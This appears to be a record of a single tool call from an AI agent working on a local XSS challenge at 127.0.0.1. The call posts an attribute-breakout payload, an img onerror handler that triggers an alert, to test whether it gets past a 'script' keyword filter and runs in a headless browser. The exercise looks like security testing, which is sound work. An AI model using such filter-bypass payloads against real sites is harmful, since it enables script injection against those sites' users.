# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试img onerror是否绕过script关键词过滤并可能触发headless浏览器执行","directly_call_identifier":"post_img_onerror_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\"\u003e\u003cimg src=x onerror=alert(/XSS/.source)\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32776/xss25"}}
```

